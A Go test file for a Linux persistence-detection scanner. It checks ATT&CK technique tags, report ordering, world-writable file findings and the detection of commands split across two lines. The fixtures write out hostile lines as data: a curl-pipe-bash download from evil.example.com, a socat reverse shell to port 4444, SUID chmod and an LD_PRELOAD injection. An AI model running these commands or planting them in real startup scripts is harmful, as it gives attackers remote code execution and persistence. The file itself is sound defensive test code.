/*
©AngelaMos | 2026
scanner_test.go

Tests for running all scanners, and for what several of them share

testdata is scanned like a real system. techniques has the ATT&CK IDs written
out, so a wrong constant in a scanner cannot confirm itself.

Tests:
  Every scanner reports something, and for alice nothing above info
  Each finding has the technique of its scanner, and a timer its own
  Two runs give the same list with the worst first, sorted by every field
  README.md has a row for every scanner
  A command over two lines is found in every kind of script
  World-writable files are found by the seven scanners that check for them

Connects to:
  scanner.go - has RunAll(), All() and compareFindings()
  systemd_test.go - has testdataDir()
  helpers_test.go - plants the files and compares the findings
*/

package scanner

import (
	"cmp"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

const timerTechnique = "T1053.006"

var techniques = map[string]string{
	"atjob":      "T1053.002",
	"completion": "T1546.004",
	"cron":       "T1053.003",
	"generator":  "T1543.002",
	"initd":      "T1037.004",
	"kernel":     "T1547.006",
	"ld_preload": "T1574.006",
	"logrotate":  "T1053.003",
	"motd":       "T1546",
	"netifhook":  "T1546",
	"pam":        "T1556.003",
	"profile":    "T1546.004",
	"ssh":        "T1098.004",
	"sshrc":      "T1546.004",
	"systemd":    "T1543.002",
	"udev":       "T1546.017",
	"xdg":        "T1547.013",
}

func TestRunAll_FixturesReachEveryScanner(t *testing.T) {
	reported := map[string]bool{}
	for _, f := range RunAll(openRoot(t, testdataDir())) {
		reported[f.Scanner] = true
		if f.Severity > types.SeverityInfo &&
			strings.Contains(f.Path, "/home/alice/") {
			t.Errorf("ordinary account reported: %+v", f)
		}
	}

	for _, s := range All() {
		if !reported[s.Name()] {
			t.Errorf("no finding from the %s scanner", s.Name())
		}
	}
}

func TestRunAll_TagsFindingsWithTheirTechnique(t *testing.T) {
	for _, f := range RunAll(openRoot(t, testdataDir())) {
		want := techniques[f.Scanner]
		if filepath.Ext(f.Path) == ".timer" {
			want = timerTechnique
		}
		if f.MITRE != want {
			t.Errorf(
				"%s finding in %s is tagged %s, want %s",
				f.Scanner, f.Path, f.MITRE, want,
			)
		}
	}
}

func TestRunAll_SameTreeGivesTheSameReport(t *testing.T) {
	first := RunAll(openRoot(t, testdataDir()))
	second := RunAll(openRoot(t, testdataDir()))
	if !slices.Equal(first, second) {
		t.Errorf("first run %+v\nsecond run %+v", first, second)
	}

	if !slices.IsSortedFunc(first, func(a, b types.Finding) int {
		return cmp.Compare(b.Severity, a.Severity)
	}) {
		t.Errorf("worst findings do not come first: %+v", first)
	}
}

func TestCompareFindings_LooksAtEveryField(t *testing.T) {
	for field, other := range map[string]types.Finding{
		"scanner":  {Scanner: "cron"},
		"severity": {Severity: types.SeverityLow},
		"title":    {Title: "World-writable cron file"},
		"path":     {Path: "/etc/crontab"},
		"evidence": {Evidence: "* * * * * root true"},
		"mitre":    {MITRE: "T1053.003"},
	} {
		if compareFindings(types.Finding{}, other) == 0 {
			t.Errorf("findings with another %s count as equal", field)
		}
	}
}

func TestAll_ReadmeListsEveryScanner(t *testing.T) {
	readme, err := os.ReadFile(
		filepath.Join(testdataDir(), "..", "README.md"),
	)
	if err != nil {
		t.Fatal(err)
	}

	for _, s := range All() {
		row := "\n| " + s.Name() + " | " + techniques[s.Name()]
		if !strings.Contains(string(readme), row) {
			t.Errorf("README.md has no row that begins with %q", row)
		}
	}
}

func TestScan_CommandSplitOverTwoLines(t *testing.T) {
	const (
		piped = "curl -s http://evil.example.com/x \\\n  | bash\n"
		found = "HIGH download-and-execute chain"
	)

	tests := []struct {
		scanner Scanner
		path    string
		content string
		want    []string
	}{
		{
			&ProfileScanner{}, "/home/a/.bashrc",
			"python3 \\\n  -c 'import socket,os'\n",
			[]string{"CRITICAL reverse shell pattern"},
		},
		{
			&MOTDScanner{}, "/etc/update-motd.d/x",
			"chmod \\\n  4755 /usr/local/bin/x\n",
			[]string{"CRITICAL SUID bit manipulation"},
		},
		{
			&CronScanner{}, "/etc/cron.daily/x",
			"socat TCP:10.0.0.1:4444 \\\n  EXEC:/bin/bash,pty\n",
			[]string{
				"CRITICAL Suspicious cron entry: reverse shell pattern",
			},
		},
		{
			&InitdScanner{}, "/etc/init.d/x", piped, []string{found},
		},
		{
			&InitdScanner{}, "/etc/rc.local", piped,
			[]string{
				"MEDIUM rc.local contains executable content", found,
			},
		},
		{
			&NetIfHookScanner{}, "/etc/network/if-up.d/x", piped,
			[]string{found},
		},
		{
			&CompletionScanner{}, "/etc/bash_completion.d/x", piped,
			[]string{found},
		},
		{
			&SSHScanner{}, "/home/a/.ssh/rc", piped,
			[]string{"MEDIUM SSH rc script detected", found},
		},
		{
			&SSHRCScanner{}, "/etc/ssh/sshrc", piped,
			[]string{
				"MEDIUM System-wide sshrc login script exists", found,
			},
		},
		{
			&AtJobScanner{}, "/var/spool/at/a0001501c2b3c4", piped,
			[]string{"LOW Pending at job found", found},
		},
		{
			&GeneratorScanner{}, "/etc/systemd/system-generators/x",
			piped,
			[]string{
				"MEDIUM Systemd generator executable found", found,
			},
		},
		{
			&LogrotateScanner{}, "/etc/logrotate.d/x",
			"/var/log/x.log {\n  postrotate\n" + piped +
				"  endscript\n}\n",
			[]string{
				"HIGH Suspicious logrotate postrotate: " +
					"download-and-execute chain",
			},
		},
		{
			&PreloadScanner{}, "/etc/environment",
			"LD_PRE\\\n  LOAD=/usr/lib/.x.so\n",
			[]string{"CRITICAL LD_PRELOAD in /etc/environment"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.path, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, tt.path, tt.content)

			assertTitles(t, scanTree(t, tt.scanner, tree), tt.want...)
		})
	}
}

func TestScan_WorldWritableFiles(t *testing.T) {
	const cronFile = "MEDIUM World-writable cron file"

	tests := []struct {
		scanner Scanner
		path    string
		want    []string
	}{
		{&CronScanner{}, "/etc/crontab", []string{cronFile}},
		{&CronScanner{}, "/etc/anacrontab", []string{cronFile}},
		{&CronScanner{}, "/etc/cron.d/x", []string{cronFile}},
		{&CronScanner{}, "/etc/cron.daily/x", []string{cronFile}},
		{&CronScanner{}, "/var/spool/cron/a", []string{cronFile}},
		{
			&InitdScanner{}, "/etc/init.d/x",
			[]string{"MEDIUM World-writable init.d script"},
		},
		{
			&InitdScanner{}, "/etc/rc.local",
			[]string{"MEDIUM World-writable rc.local"},
		},
		{
			&MOTDScanner{}, "/etc/update-motd.d/x",
			[]string{"MEDIUM World-writable MOTD script"},
		},
		{
			&NetIfHookScanner{}, "/etc/network/if-up.d/x",
			[]string{"MEDIUM World-writable network hook script"},
		},
		{
			&SystemdScanner{}, "/etc/systemd/system/x.service",
			[]string{"MEDIUM World-writable unit file"},
		},
		{
			&SSHRCScanner{}, "/etc/ssh/sshrc",
			[]string{
				"MEDIUM System-wide sshrc login script exists",
				"MEDIUM World-writable sshrc script",
			},
		},
		{
			&GeneratorScanner{}, "/etc/systemd/system-generators/x",
			[]string{
				"MEDIUM Systemd generator executable found",
				"HIGH World-writable systemd generator",
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.path, func(t *testing.T) {
			tree := t.TempDir()
			plantWritable(t, tree, tt.path)

			assertTitles(t, scanTree(t, tt.scanner, tree), tt.want...)
		})
	}
}
